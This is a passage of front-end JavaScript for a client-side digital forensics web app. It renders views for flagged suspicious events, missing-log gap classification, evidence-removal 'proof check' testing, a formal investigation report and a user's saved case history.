                    <tr class="clickable flagged-row" data-open-ev="${esc(h.eventId)}">
                      <td class="mono small text-cyan">${esc(h.eventId)}</td>
                      <td><span class="pill pill-red">${esc(h.process)} · ${esc(h.user)}</span></td>
                      <td><strong>${esc(h.host)}</strong></td>
                      <td class="mono small">${esc(h.shortTime)}</td>
                      <td class="small">${esc(h.reason)}</td>
                    </tr>
                  `).join('')}
                </tbody>
              </table>
            </div>
          ` : '<div class="small muted">No disguised attack actions found in your current logs.</div>'}
        </div>
      ` : ''}

      ${state.noiseFilter === 'normal' ? `
        <div class="card">
          <h2 class="card-title">Everyday Safe Background Logs</h2>
          <p class="card-desc">Thousands of routine entries grouped together so you can focus only on what matters.</p>
          <div style="display:grid; gap:10px;">
            ${ns.normalGroups.map((g) => `
              <div class="skew-card">
                <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:6px;">
                  <strong>${esc(g.label)}</strong>
                  <span class="mono small text-cyan">${g.count.toLocaleString()} logs (${g.pct}%)</span>
                </div>
                <div class="meter-bar" style="height:9px;">
                  <div class="meter-fill" style="width:${Math.max(2, g.pct)}%; background:linear-gradient(90deg, #3b82f6, #38bdf8);"></div>
                </div>
              </div>
            `).join('') || '<div class="small muted">No everyday safe logs found.</div>'}
          </div>
        </div>
      ` : ''}
    `;
  }

  function renderGaps() {
    if (!state.hasParsed) {
      return renderEmptyState(
        'STEP 4 · MISSING LOGS',
        'No logs to check yet',
        'Upload or paste your logs in Log Reader and click "Read My Logs" to spot deleted or skipped log entries.'
      );
    }
    const gr = state.gapResult;
    const causeColor = {
      'Cleared by Attacker': 'var(--rose)',
      'Computer Offline': 'var(--blue)',
      'Deleted by Mistake': 'var(--amber)',
      'Not Recorded': 'var(--violet)'
    };

    return `
      <div class="view-header">
        <div>
          <div class="view-eyebrow">STEP 4 · MISSING LOGS</div>
          <h1 class="view-title">Missing or Deleted Logs</h1>
          <p class="view-subtitle">If log numbers skip ahead or a computer goes quiet, this page warns you and explains the most likely reason: deleted by attacker, computer turned off, mistake, or never saved.</p>
        </div>
        <span class="pill pill-amber">${gr.gaps.length} Gaps Found</span>
      </div>

      <!-- 4 Root Cause Cards -->
      <div class="grid-4 mb-16">
        ${Object.entries(gr.causeCounts).map(([cause, count]) => `
          <div class="kpi-card" style="--accent:${causeColor[cause] || 'var(--cyan)'};">
            <div class="kpi-label">${esc(cause)}</div>
            <div class="kpi-value">${count}</div>
            <div class="kpi-sub">${
              cause === 'Cleared by Attacker' ? 'Event 1102 / wevtutil signatures' :
              cause === 'Computer Offline' ? 'Shutdown + reboot silence window' :
              cause === 'Deleted by Mistake' ? 'Admin cleanup script artifact' :
              'Sampling / logging policy off'
            }</div>
          </div>
        `).join('')}
      </div>

      <!-- Sequence Continuity Strip Charts -->
      <div class="card mb-16">
        <div style="display:flex; justify-content:space-between; align-items:center; flex-wrap:wrap; gap:8px; margin-bottom:10px;">
          <h2 class="card-title" style="margin:0;">Log Sequence Number Continuity Strips</h2>
          <div style="display:flex; gap:12px; font-size:11px; color:var(--text-2);">
            <span><span style="display:inline-block;width:10px;height:10px;background:#10b981;border-radius:2px;margin-right:4px;"></span>Intact</span>
            <span><span style="display:inline-block;width:10px;height:10px;background:#f59e0b;border-radius:2px;margin-right:4px;"></span>Benign / Mistake Gap</span>
            <span><span style="display:inline-block;width:10px;height:10px;background:#f43f5e;border-radius:2px;margin-right:4px;"></span>Cleared by Attacker</span>
          </div>
        </div>
        ${gr.hostStrips.map((s) => Charts.renderSequenceStrip(s)).join('')}
      </div>

      <!-- Detailed Gap Forensic Cards -->
      <div style="display:grid; gap:14px;">
        ${gr.gaps.map((g) => {
          const pillCls = g.cause === 'Cleared by Attacker' ? 'pill-red' : g.cause === 'Computer Offline' ? 'pill-cyan' : g.cause === 'Deleted by Mistake' ? 'pill-amber' : 'pill-violet';
          return `
            <div class="card" style="border-left:4px solid ${causeColor[g.cause] || 'var(--amber)'};">
              <div style="display:flex; justify-content:space-between; align-items:flex-start; flex-wrap:wrap; gap:10px; margin-bottom:8px;">
                <div>
                  <span class="mono small text-cyan">${esc(g.id)}</span>
                  <span class="pill ${pillCls}" style="margin-left:6px;">${esc(g.cause)}</span>
                  <span class="pill" style="margin-left:4px;">${esc(g.type)}</span>
                  <h3 style="margin:6px 0 2px; font-size:16px; color:#fff;">${esc(g.host)} · ${esc(g.sourceFile)} (${g.startSeq != null ? `#${g.startSeq} → #${g.endSeq}` : `${g.startTime} → ${g.endTime}`})</h3>
                </div>
                <div style="text-align:right;">
                  <div class="mono" style="font-size:20px; font-weight:800; color:${causeColor[g.cause]};">${g.missingCount} missing</div>
                  <div class="small muted">Classification confidence: <strong>${g.confidence}%</strong></div>
                </div>
              </div>
              <p class="small" style="color:var(--text-1); margin:0 0 12px;">${esc(g.explanation)}</p>
              <div style="display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
                <span class="small muted mono">Window: ${esc(g.startTime)} → ${esc(g.endTime)} (${g.durationSec}s)</span>
                <button class="btn btn-sm" data-open-ev="${esc(g.beforeEventId)}">Inspect Last Before Gap (${esc(g.beforeEventId)})</button>
                <button class="btn btn-sm" data-open-ev="${esc(g.afterEventId)}">Inspect First After Gap (${esc(g.afterEventId)})</button>
              </div>
            </div>
          `;
        }).join('')}
      </div>
    `;
  }

  function renderProofLab() {
    if (!state.hasParsed) {
      return renderEmptyState(
        'STEP 5 · PROOF CHECK',
        'Nothing to check yet',
        'Upload or paste your logs in Log Reader and click "Read My Logs" so we can link every finding to its proof.'
      );
    }
    const claims = state.selectedClaimFilter === 'ALL'
      ? state.evaluatedClaims
      : state.evaluatedClaims.filter((c) => c.id === state.selectedClaimFilter);

    const verdictText = (v) => (v === 'PROVEN' ? 'PROVEN' : v === 'WEAKENED' ? 'WEAK' : 'NOT PROVEN');
    const roleText = (r) => (r === 'PRIMARY' ? 'MAIN CLUE' : r === 'CORROBORATING' ? 'SUPPORTING' : 'EXTRA');
    const impactText = (i) => (i === 'KEYSTONE' ? 'MUST-HAVE' : i === 'REINFORCING' ? 'HELPFUL' : 'EXTRA');

    const proven = state.evaluatedClaims.filter((c) => c.verdict === 'PROVEN').length;
    const weakened = state.evaluatedClaims.filter((c) => c.verdict === 'WEAKENED').length;
    const collapsed = state.evaluatedClaims.filter((c) => c.verdict === 'COLLAPSED').length;

    return `
      <div class="view-header">
        <div>
          <div class="view-eyebrow">STEP 5 · PROOF CHECK (WHAT IS NEW)</div>
          <h1 class="view-title">Remove Any Clue &amp; See If the Answer Still Holds</h1>
          <p class="view-subtitle">Every finding points right to the log line behind it. Turn off any clue below to see how much our answer depends on it — or click <strong>Test Every Clue</strong>.</p>
        </div>
        <div style="display:flex; gap:8px; flex-wrap:wrap;">
          ${state.removedProofIds.size > 0 ? `<button class="btn btn-green btn-sm" id="btnRestoreAllProofs">↩ Bring Back All (${state.removedProofIds.size})</button>` : ''}
          <button class="btn btn-violet btn-sm" id="btnSweepAll">⚡ Test Every Clue</button>
          <button class="btn btn-sm" id="btnProofSaveHistory">Save Changes</button>
          <button class="btn btn-primary btn-sm" id="btnOpenReportFromProof">Open Summary Report</button>
        </div>
      </div>

      <!-- Summary Counters -->
      <div class="grid-4 mb-16">
        <div class="kpi-card" style="--accent:#22c55e;">
          <div class="kpi-label">Proven</div>
          <div class="kpi-value">${proven}</div>
          <div class="kpi-sub">Enough strong proof</div>
        </div>
        <div class="kpi-card" style="--accent:#f59e0b;">
          <div class="kpi-label">Weak</div>
          <div class="kpi-value">${weakened}</div>
          <div class="kpi-sub">Missing some helpful clues</div>
        </div>
        <div class="kpi-card" style="--accent:#f43f5e;">
          <div class="kpi-label">Not Proven</div>
          <div class="kpi-value">${collapsed}</div>
          <div class="kpi-sub">Fails without the removed clue</div>
        </div>
        <div class="kpi-card" style="--accent:#a855f7;">
          <div class="kpi-label">Clues Removed</div>
          <div class="kpi-value">${state.removedProofIds.size}</div>
          <div class="kpi-sub">Turned off for testing</div>
        </div>
      </div>

      <!-- Filter Tabs -->
      <div class="tabs">
        <button class="tab-btn ${state.selectedClaimFilter === 'ALL' ? 'active' : ''}" data-claim-filter="ALL">All Findings (${state.evaluatedClaims.length})</button>
        ${state.evaluatedClaims.map((c) => `
          <button class="tab-btn ${state.selectedClaimFilter === c.id ? 'active' : ''}" data-claim-filter="${esc(c.id)}">
            ${esc(c.id)} · ${c.verdict === 'PROVEN' ? '✓' : c.verdict === 'WEAKENED' ? '⚠' : '✕'}
          </button>
        `).join('')}
      </div>

      <!-- Claim Cards -->
      ${claims.map((c) => {
        const meterColor = c.verdict === 'PROVEN' ? '#22c55e' : c.verdict === 'WEAKENED' ? '#f59e0b' : '#f43f5e';
        const verdictPill = c.verdict === 'PROVEN' ? 'pill-green' : c.verdict === 'WEAKENED' ? 'pill-amber' : 'pill-red';
        const sweep = state.sweepResults[c.id];
        return `
          <div class="claim-card verdict-${c.verdict}">
            <div class="claim-header">
              <div style="flex:1; min-width:260px;">
                <div style="display:flex; gap:6px; flex-wrap:wrap; align-items:center;">
                  <span class="mono small text-cyan">${esc(c.id)}</span>
                  <span class="pill">${esc(c.stage)}</span>
                  <span class="pill ${verdictPill}">${verdictText(c.verdict)}</span>
                </div>
                <div class="claim-statement">${esc(c.statement)}</div>
                <div class="small muted">${esc(c.reason)}</div>
              </div>
              <div class="confidence-meter">
                <div class="mono" style="font-size:22px; font-weight:800; color:${meterColor};">${c.confidence}%</div>
                <div class="small muted">Needs at least ${c.requiredThreshold}%</div>
                <div class="meter-bar">
                  <div class="meter-fill" style="width:${c.confidence}%; background:${meterColor};"></div>
                </div>
                <button class="btn btn-sm" style="margin-top:8px;" data-sweep-claim="${esc(c.id)}">⚡ Test Each Clue</button>
              </div>
            </div>

            <div class="proof-list">
              ${c.proofs.map((p) => {
                const isRemoved = state.removedProofIds.has(p.eventId);
                const sw = sweep ? sweep.find((s) => s.eventId === p.eventId) : null;
                return `
                  <div class="proof-item ${isRemoved ? 'removed' : ''}">
                    <div class="proof-left">
                      <div class="proof-meta">
                        <code class="text-cyan small">${esc(p.eventId)}</code>
                        <span class="pill ${p.role === 'PRIMARY' ? 'pill-red' : 'pill-cyan'}">${roleText(p.role)}</span>
                        <span class="small muted">${esc(p.host)} · ${esc(p.sourceFile)} · ${esc(p.shortTime)}</span>
                        ${sw ? `<span class="pill ${sw.impact === 'KEYSTONE' ? 'pill-red' : sw.impact === 'REINFORCING' ? 'pill-amber' : 'pill-green'}">${impactText(sw.impact)} (-${sw.dropPct}%)</span>` : ''}
                      </div>
                      <div class="proof-summary"><strong>${esc(p.clause)}:</strong> ${esc(p.summary)}</div>
                    </div>
                    <div class="proof-actions">
                      <button class="btn btn-sm" data-open-ev="${esc(p.eventId)}">See Log</button>
                      <button class="btn btn-sm ${isRemoved ? 'btn-green' : 'btn-danger'}" data-toggle-proof="${esc(p.eventId)}">
                        ${isRemoved ? '↩ Bring Back' : '⊗ Remove Clue'}
                      </button>
                    </div>
                  </div>
                `;
              }).join('')}
            </div>
          </div>
        `;
      }).join('')}
    `;
  }

  // =========================================================================
  // Formal Digital Forensics Investigation Report (9-Section Standard Format)
  // =========================================================================
  function getFormalReportSeal() {
    const sig = `${state.dataset.caseId}|${state.rawEvents.length}|${state.evaluatedClaims.map((c) => `${c.id}:${c.verdict}:${c.confidence}`).join(',')}|${[...state.removedProofIds].sort().join(',')}`;
    return Engines.fastHash(sig).toUpperCase();
  }

  function formalStatus(verdict) {
    if (verdict === 'PROVEN') return { label: 'SUBSTANTIATED', cls: 'ok' };
    if (verdict === 'WEAKENED') return { label: 'PARTIALLY SUBSTANTIATED', cls: 'warn' };
    return { label: 'UNSUBSTANTIATED', cls: 'bad' };
  }

  function buildMarkdownReport() {
    const nowIso = new Date().toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
    const seal = getFormalReportSeal();
    const ns = state.threatResult.noiseStats || { totalNoise: 0, falseAlarmCount: 0, hiddenRiskCount: 0, pureNormalCount: 0, normalGroups: [] };
    const keyEvents = state.normResult.events.filter((e) => state.threatResult.flaggedEventIds.has(e.id)).slice(0, 25);
    const profiles = Object.values(state.hostProfiles || {});

    const lines = [
      `# DIGITAL FORENSICS INVESTIGATION REPORT`,
      `**Classification:** CONFIDENTIAL — INTERNAL INVESTIGATION`,
      `**Case ID:** ${state.dataset.caseId} | **Report Ref:** DFIR-${state.dataset.caseId}-01`,
      `**Case Title:** ${state.dataset.caseTitle}`,
      `**Date Generated:** ${nowIso}`,
      `**Integrity Seal:** \`${seal}\``,
      ``,
      `---`,
      `## 1. Executive Summary`,
      `This report presents the findings of a structured digital forensics examination of **${state.rawEvents.length.toLocaleString()}** log records collected across **${state.fileSummaries.length}** source file(s). Following format normalization, clock-drift alignment, noise filtering (${state.threatResult.noiseReductionPct}% benign traffic excluded), and log continuity auditing, **${state.threatResult.flaggedEventIds.size}** events of interest were isolated across **${state.evaluatedClaims.length}** forensic finding(s). **${state.gapResult.gaps.length}** missing-log integrity gap(s) were recorded.`,
      ``,
      `- **Total Records Examined:** ${state.rawEvents.length.toLocaleString()}`,
      `- **Flagged Events of Interest:** ${state.threatResult.flaggedEventIds.size}`,
      `- **Cleared False Alarms:** ${ns.falseAlarmCount}`,
      `- **Disguised / Hidden Risks Caught:** ${ns.hiddenRiskCount}`,
      `- **Missing Log Gaps:** ${state.gapResult.gaps.length}`,
      `- **Active Counterfactual Removals:** ${state.removedProofIds.size} (${[...state.removedProofIds].join(', ') || 'None'})`,
      ``,
      `## 2. Scope & Evidence Inventory (Chain of Custody)`,
      `| Source File | Format | Records | Size (KB) | Integrity Digest | Status |`,
      `| :--- | :--- | ---: | ---: | :--- | :--- |`,
      ...state.fileSummaries.map((f) => `| ${f.name} | ${f.format} | ${f.count} | ${f.sizeKb} | \`${Engines.fastHash(f.sampleRaw || f.name)}\` | ${f.error ? 'ERROR' : 'VERIFIED'} |`),
      ``,
      `## 3. Time Normalization Methodology`,
      `All heterogeneous timestamps were converted to Coordinated Universal Time (UTC) prior to correlation:`,
      `| Host / Source | Raw Format | Clock Offset Applied |`,
      `| :--- | :--- | :--- |`,
      ...profiles.map((p) => `| ${p.host} | ${p.rawFormat} | ${formatOffset(state.hostCorrections[p.host] ?? 0)} |`),
      ``,
      `## 4. Chronological Timeline of Key Events`,
      `| UTC Time | Evidence ID | Host | Account | Process | Event Summary |`,
      `| :--- | :--- | :--- | :--- | :--- | :--- |`,
      ...keyEvents.map((e) => `| ${e.shortTime} | ${e.id} | ${e.host} | ${e.user} | ${e.process} | ${e.message.slice(0, 80).replace(/\|/g, '/')} |`),
      ``,
      `## 5. Detailed Findings & Evidence Verification Matrix`,
      ...state.evaluatedClaims.map((c, idx) => {
        const fs = formalStatus(c.verdict);
        return [
          `### Finding 5.${idx + 1} (${c.id}) — **${fs.label}** (${c.confidence}% confidence)`,
          `${c.statement}`,
          `- **Assessment:** ${c.reason}`,
          `- **Supporting Evidence Citations:**`,
          ...c.proofs.map((p) => `  - \`${p.eventId}\` [${state.removedProofIds.has(p.eventId) ? 'REMOVED IN TEST' : 'ACTIVE'}] (${p.role}, sha:\`${p.hash.slice(0, 8)}\`) — ${p.clause}: ${p.summary}`),
          ``
        ].join('\n');
      }),
      `## 6. Noise & False-Alarm Assessment`,
      `- **Normal Background Traffic Filtered:** ${ns.pureNormalCount.toLocaleString()} records`,
      `- **Benign False Alarms Cleared:** ${ns.falseAlarmCount} record(s) reviewed and excluded from attribution`,
      `- **Disguised Attacks Surfaced:** ${ns.hiddenRiskCount} record(s) abusing standard system utilities or valid accounts`,
      ``,
      `## 7. Log Integrity & Missing Record Gaps`,
      ...(state.gapResult.gaps.length
        ? [`| Gap ID | Host | Type | Missing | Window (UTC) | Likely Cause | Confidence |`, `| :--- | :--- | :--- | ---: | :--- | :--- | ---: |`, ...state.gapResult.gaps.map((g) => `| ${g.id} | ${g.host} | ${g.type} | ${g.missingCount} | ${g.startTime}–${g.endTime} | ${g.cause} | ${g.confidence}% |`)]
        : [`No sequence breaks or abnormal silence windows were detected.`]),
      ``,
      `## 8. Recommended Remediation Actions`,
      `1. **Immediate Containment:** Isolate affected hosts and block malicious external IP addresses observed in the timeline.`,
      `2. **Credential Hygiene:** Reset passwords and revoke active tokens/sessions for compromised accounts.`,
      `3. **Logging Hardening:** Forward audit logs off-host in real time and alert immediately on audit log clear events.`,
      `4. **Continuous Monitoring:** Retain rule coverage for disguised administrative tooling and abnormal outbound transfers.`,
      ``,
      `## 9. Analyst Sign-Off & Integrity Attestation`,
      `Lead Investigator: ________________________   Date: ____________`,
      `Technical Reviewer: _______________________   Date: ____________`,
      `Report Seal: \`${seal}\` — Generated locally inside the investigator's web browser.`
    ];
    return lines.join('\n');
  }

  function openReportModal() {
    const body = document.getElementById('reportModalBody');
    const nowUtc = new Date().toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
    const seal = getFormalReportSeal();
    const ns = state.threatResult.noiseStats || { totalNoise: 0, falseAlarmCount: 0, hiddenRiskCount: 0, pureNormalCount: 0, normalGroups: [] };
    const profiles = Object.values(state.hostProfiles || {});
    const keyEvents = state.normResult.events.filter((e) => state.threatResult.flaggedEventIds.has(e.id)).slice(0, 20);
    const substantiated = state.evaluatedClaims.filter((c) => c.verdict === 'PROVEN').length;

    body.innerHTML = `
      <article class="formal-report" id="formalReportDoc">
        <header class="fr-letterhead">
          <div>
            <div class="fr-org">CyberTrace X · Digital Forensics Unit</div>
            <h1 class="fr-title">Digital Forensics Investigation Report</h1>
            <div class="fr-sub">Formal Evidence Analysis, Timeline Reconstruction &amp; Integrity Assessment</div>
          </div>
          <div style="text-align:right;">
            <div class="fr-class-badge">CONFIDENTIAL · INTERNAL</div>
            <div style="font-family:var(--font-mono); font-size:10.5px; color:#334155;">Ref: DFIR-${esc(state.dataset.caseId)}-01</div>
          </div>
        </header>

        <div class="fr-meta-grid">
          <div><strong>Case Identifier</strong><span>${esc(state.dataset.caseId)}</span></div>
          <div><strong>Report Generated</strong><span>${esc(nowUtc)}</span></div>
          <div><strong>Processing Mode</strong><span>Local Browser · Offline</span></div>
          <div><strong>Integrity Seal</strong><span>${esc(seal)}</span></div>
        </div>

        <section class="fr-section">
          <h3>1. Executive Summary</h3>
          <p style="margin:0 0 8px;">
            This formal forensic examination analyzed <strong>${state.rawEvents.length.toLocaleString()}</strong> log record(s) from <strong>${state.fileSummaries.length}</strong> evidence source(s) for case <em>${esc(state.dataset.caseTitle)}</em>. After unifying formats, synchronizing host clocks to UTC, filtering benign background noise (${state.threatResult.noiseReductionPct}% excluded), and auditing log continuity, <strong>${state.threatResult.flaggedEventIds.size}</strong> event(s) of interest were isolated across <strong>${state.evaluatedClaims.length}</strong> numbered finding(s) (${substantiated} substantiated). <strong>${state.gapResult.gaps.length}</strong> missing-log gap(s) were documented.
          </p>
          <div class="fr-kpi-row">
            <div class="fr-kpi"><div class="v">${state.rawEvents.length.toLocaleString()}</div><div class="l">Total Records</div></div>
            <div class="fr-kpi"><div class="v">${state.threatResult.flaggedEventIds.size}</div><div class="l">Events of Interest</div></div>
            <div class="fr-kpi"><div class="v">${ns.falseAlarmCount}</div><div class="l">False Alarms Cleared</div></div>
            <div class="fr-kpi"><div class="v">${state.gapResult.gaps.length}</div><div class="l">Log Gaps Found</div></div>
            <div class="fr-kpi"><div class="v">${substantiated}/${state.evaluatedClaims.length}</div><div class="l">Substantiated</div></div>
          </div>
        </section>

        <section class="fr-section">
          <h3>2. Scope &amp; Evidence Inventory (Chain of Custody)</h3>
          <table class="fr-table">
            <thead><tr><th>Exhibit ID</th><th>Source Filename</th><th>Format</th><th>Records</th><th>Size (KB)</th><th>Sample Hash</th><th>Status</th></tr></thead>
            <tbody>
              ${state.fileSummaries.map((f, i) => `
                <tr>
                  <td style="font-family:var(--font-mono);">EX-${String(i + 1).padStart(2, '0')}</td>
                  <td><strong>${esc(f.name)}</strong></td>
                  <td>${esc(f.format)}</td>
                  <td>${f.count.toLocaleString()}</td>
                  <td>${f.sizeKb}</td>
                  <td style="font-family:var(--font-mono);">${esc(Engines.fastHash(f.sampleRaw || f.name))}</td>
                  <td><span class="fr-status ${f.error ? 'bad' : 'ok'}">${f.error ? 'ERROR' : 'VERIFIED'}</span></td>
                </tr>
              `).join('')}
            </tbody>
          </table>
        </section>

        <section class="fr-section">
          <h3>3. Time Normalization Methodology</h3>
          <p style="margin:0 0 6px; color:#334155;">Each device clock was normalized to Coordinated Universal Time (UTC) so events appear in accurate chronological order. Temporal order checks remaining out of sequence: <strong>${state.normResult.normParadoxCount}</strong>.</p>
          <table class="fr-table">
            <thead><tr><th>Host / Device</th><th>Original Time Format</th><th>Clock Adjustment Applied</th><th>Status</th></tr></thead>
            <tbody>
              ${profiles.map((p) => {
                const off = Number(state.hostCorrections[p.host] ?? 0);
                return `
                  <tr>
                    <td><strong>${esc(p.host)}</strong></td>
                    <td>${esc(p.rawFormat)}</td>
                    <td style="font-family:var(--font-mono);">${formatOffset(off)}</td>
                    <td><span class="fr-status ok">NORMALIZED</span></td>
                  </tr>
                `;
              }).join('')}
            </tbody>
          </table>
        </section>

        <section class="fr-section">
          <h3>4. Chronological Timeline of Events of Interest</h3>
          ${keyEvents.length ? `
            <table class="fr-table">
              <thead><tr><th>UTC Time</th><th>Evidence ID</th><th>Host</th><th>Account</th><th>Process</th><th>Summary</th></tr></thead>
              <tbody>
                ${keyEvents.map((e) => `
                  <tr>
                    <td style="font-family:var(--font-mono); white-space:nowrap;">${esc(e.shortTime)}</td>
                    <td style="font-family:var(--font-mono); white-space:nowrap;">${esc(e.id)}</td>
                    <td>${esc(e.host)}</td>
                    <td>${esc(e.user)}</td>
                    <td style="font-family:var(--font-mono);">${esc(e.process)}</td>
                    <td>${esc(e.message.slice(0, 88))}</td>
                  </tr>
                `).join('')}
              </tbody>
            </table>
          ` : '<p style="color:#475569; margin:0;">No events of interest matched active rules.</p>'}
        </section>

        <section class="fr-section">
          <h3>5. Detailed Findings &amp; Evidence Verification Matrix</h3>
          ${state.removedProofIds.size ? `<p style="margin:0 0 8px; color:#92400e;"><strong>Counterfactual Notice:</strong> ${state.removedProofIds.size} evidence record(s) are currently excluded for verification testing (${esc([...state.removedProofIds].join(', '))}). Statuses below reflect the live re-evaluation.</p>` : ''}
          ${state.evaluatedClaims.length ? state.evaluatedClaims.map((c, idx) => {
            const fs = formalStatus(c.verdict);
            return `
              <div class="fr-finding ${c.verdict}">
                <div style="display:flex; justify-content:space-between; align-items:center; gap:8px; flex-wrap:wrap; margin-bottom:4px;">
                  <strong>Finding 5.${idx + 1} (${esc(c.id)}) · ${esc(c.stage)}</strong>
                  <span class="fr-status ${fs.cls}">${fs.label} (${c.confidence}%)</span>
                </div>
                <div style="margin-bottom:4px;">${esc(c.statement)}</div>
                <div style="font-size:11px; color:#475569; margin-bottom:5px;"><em>Assessment:</em> ${esc(c.reason)}</div>
                <div style="font-size:10.5px; font-family:var(--font-mono); color:#334155;">
                  <strong>Citations:</strong>
                  ${c.proofs.map((p) => {
                    const rem = state.removedProofIds.has(p.eventId);
                    return `<span style="margin-right:8px; ${rem ? 'text-decoration:line-through; color:#991b1b;' : 'color:#1d4ed8;'}">[${esc(p.eventId)} · ${esc(p.hash.slice(0, 6))}${rem ? ' REMOVED' : ''}]</span>`;
                  }).join('')}
                </div>
              </div>
            `;
          }).join('') : '<p style="color:#475569; margin:0;">No formal findings generated from the supplied records.</p>'}
        </section>

        <section class="fr-section">
          <h3>6. Noise &amp; False-Alarm Assessment</h3>
          <p style="margin:0 0 6px; color:#334155;">To reduce investigator fatigue and prevent wrongful attribution, benign records were separated from suspicious indicators across three categories:</p>
          <table class="fr-table">
            <thead><tr><th>Category</th><th>Record Count</th><th>Forensic Disposition</th></tr></thead>
            <tbody>
              <tr><td><strong>Routine Background Activity</strong></td><td>${ns.pureNormalCount.toLocaleString()}</td><td><span class="fr-status ok">EXCLUDED (BENIGN)</span></td></tr>
              <tr><td><strong>Benign False Alarms</strong> (looked risky, verified safe)</td><td>${ns.falseAlarmCount}</td><td><span class="fr-status ok">CLEARED (NO FAULT)</span></td></tr>
              <tr><td><strong>Disguised Risks</strong> (normal tools/accounts misused)</td><td>${ns.hiddenRiskCount}</td><td><span class="fr-status bad">ESCALATED (FLAGGED)</span></td></tr>
            </tbody>
          </table>
        </section>

        <section class="fr-section">
          <h3>7. Log Integrity &amp; Missing Record Gaps</h3>
          ${state.gapResult.gaps.length ? `
            <table class="fr-table">
              <thead><tr><th>Gap ID</th><th>Host</th><th>Detection Type</th><th>Missing</th><th>Window (UTC)</th><th>Classification</th><th>Conf.</th></tr></thead>
              <tbody>
                ${state.gapResult.gaps.map((g) => `
                  <tr>
                    <td style="font-family:var(--font-mono);">${esc(g.id)}</td>
                    <td><strong>${esc(g.host)}</strong></td>
                    <td>${esc(g.type)}</td>
                    <td>${g.missingCount}</td>
                    <td style="font-family:var(--font-mono); white-space:nowrap;">${esc(g.startTime)}–${esc(g.endTime)}</td>
                    <td><span class="fr-status ${g.cause === 'Cleared by Attacker' ? 'bad' : g.cause === 'Computer Offline' ? 'ok' : 'warn'}">${esc(g.cause)}</span></td>
                    <td>${g.confidence}%</td>
                  </tr>
                `).join('')}
              </tbody>
            </table>
          ` : '<p style="color:#475569; margin:0;">No missing sequence breaks or abnormal silence windows detected.</p>'}
        </section>

        <section class="fr-section">
          <h3>8. Conclusions &amp; Recommended Remediation</h3>
          <ol style="margin:4px 0 0; padding-left:18px; color:#1e293b;">
            <li><strong>Containment:</strong> Isolate compromised endpoints and block confirmed external malicious IP addresses at the perimeter firewall.</li>
            <li><strong>Account &amp; Credential Reset:</strong> Rotate credentials, invalidate active sessions, and enforce multi-factor authentication on affected accounts.</li>
            <li><strong>Logging Resilience:</strong> Enable centralized write-once log forwarding and immediate alerting on audit log clear events.</li>
            <li><strong>Ongoing Detection:</strong> Maintain monitoring rules for administrative tool misuse, privilege discovery, and abnormal outbound transfers.</li>
          </ol>
        </section>

        <section class="fr-section" style="margin-bottom:0;">
          <h3>9. Investigator Sign-Off &amp; Attestation</h3>
          <p style="margin:0; font-size:11px; color:#475569;">This report reflects an unaltered, deterministic analysis of the evidence exhibits listed in Section 2. Every finding links directly to its originating log identifier and record digest.</p>
          <div class="fr-signoff">
            <div class="fr-sig-box">Lead Investigator Signature &amp; Name</div>
            <div class="fr-sig-box">Independent Reviewer Signature &amp; Name</div>
            <div class="fr-sig-box">Date / Time Signed (UTC)</div>
          </div>
          <div class="fr-seal">
            <span>REPORT SEAL: ${esc(seal)}</span>
            <span>GENERATED: ${esc(nowUtc)}</span>
            <span>CYBERTRACE X · CLIENT-SIDE FORENSICS</span>
          </div>
        </section>
      </article>
    `;
    document.getElementById('reportModal').classList.add('open');
  }

  // =========================================================================
  // Account & Saved History View
  // =========================================================================
  function renderHistory() {
    const user = state.user;
    const allHistory = Auth.getHistory();
    const q = state.historySearch.trim().toLowerCase();
    const filtered = allHistory.filter((h) => {
      if (!q) return true;
      const filesTxt = (h.fileMeta || []).map((f) => f.name).join(' ');
      return (h.caseId + ' ' + h.caseTitle + ' ' + filesTxt).toLowerCase().includes(q);
    });
    const totalLogsAcross = allHistory.reduce((s, h) => s + (h.eventCount || 0), 0);

    return `
      <div class="view-header">
        <div>
          <div class="view-eyebrow">ACCOUNT &amp; SAVED CASES</div>
          <h1 class="view-title">My History &amp; Profile</h1>
          <p class="view-subtitle">Every log check you run is saved privately under <strong>${esc(user.email)}</strong>. Sign back in anytime to reopen past cases, reports, and proof tests.</p>
        </div>
        <div style="display:flex; gap:8px; flex-wrap:wrap;">
          ${state.hasParsed ? `<button class="btn btn-primary btn-sm" id="btnHistSaveCurrent">＋ Save Current Case</button>` : ''}
          <button class="btn btn-sm" id="btnExportAccountBackup">⬇ Backup Account</button>
          <button class="btn btn-danger btn-sm" id="btnHistorySignOut">Sign Out</button>
        </div>
      </div>

      <div class="grid-4 mb-16">
        <div class="kpi-card" style="--accent:#38bdf8;">
          <div class="kpi-label">Saved Cases</div>
          <div class="kpi-value">${allHistory.length}</div>
          <div class="kpi-sub">Kept under your account</div>
        </div>
        <div class="kpi-card" style="--accent:#a855f7;">
          <div class="kpi-label">Logs Checked (All Time)</div>
          <div class="kpi-value">${totalLogsAcross.toLocaleString()}</div>
          <div class="kpi-sub">Across all saved cases</div>
        </div>
        <div class="kpi-card" style="--accent:#22c55e;">
          <div class="kpi-label">Total Sign-Ins</div>
          <div class="kpi-value">${user.loginCount || 1}</div>
          <div class="kpi-sub">Last: ${esc(formatShortDate(user.lastLoginAt))}</div>
        </div>
        <div class="kpi-card" style="--accent:#fbbf24;">
          <div class="kpi-label">Member Since</div>
          <div class="kpi-value" style="font-size:17px; padding-top:6px;">${esc(new Date(user.createdAt).toLocaleDateString('en-US', { month: 'short', day: 'numeric', year: 'numeric' }))}</div>
          <div class="kpi-sub">${esc(user.role)}</div>
        </div>
      </div>

      <div class="tabs">
        <button class="tab-btn ${state.historyTab === 'cases' ? 'active' : ''}" data-hist-tab="cases">Saved Cases (${allHistory.length})</button>
        <button class="tab-btn ${state.historyTab === 'account' ? 'active' : ''}" data-hist-tab="account">Account Details &amp; Password</button>
      </div>

      ${state.historyTab === 'cases' ? `
        <div class="card">
          <div class="filter-bar">
            <input class="input" style="flex:1; min-width:220px;" id="historySearchInput" placeholder="Search saved cases by name, ID, or file..." value="${esc(state.historySearch)}" />
            ${allHistory.length ? `<button class="btn btn-sm btn-danger" id="btnClearAllHistory">Clear History</button>` : ''}
          </div>

          ${filtered.length ? `
            <div style="display:grid; gap:12px;">
              ${filtered.map((h) => {
                const isActive = state.activeHistoryId === h.id && state.hasParsed;
                return `
                  <div class="history-card ${isActive ? 'active-case' : ''}">
                    <div class="history-head">
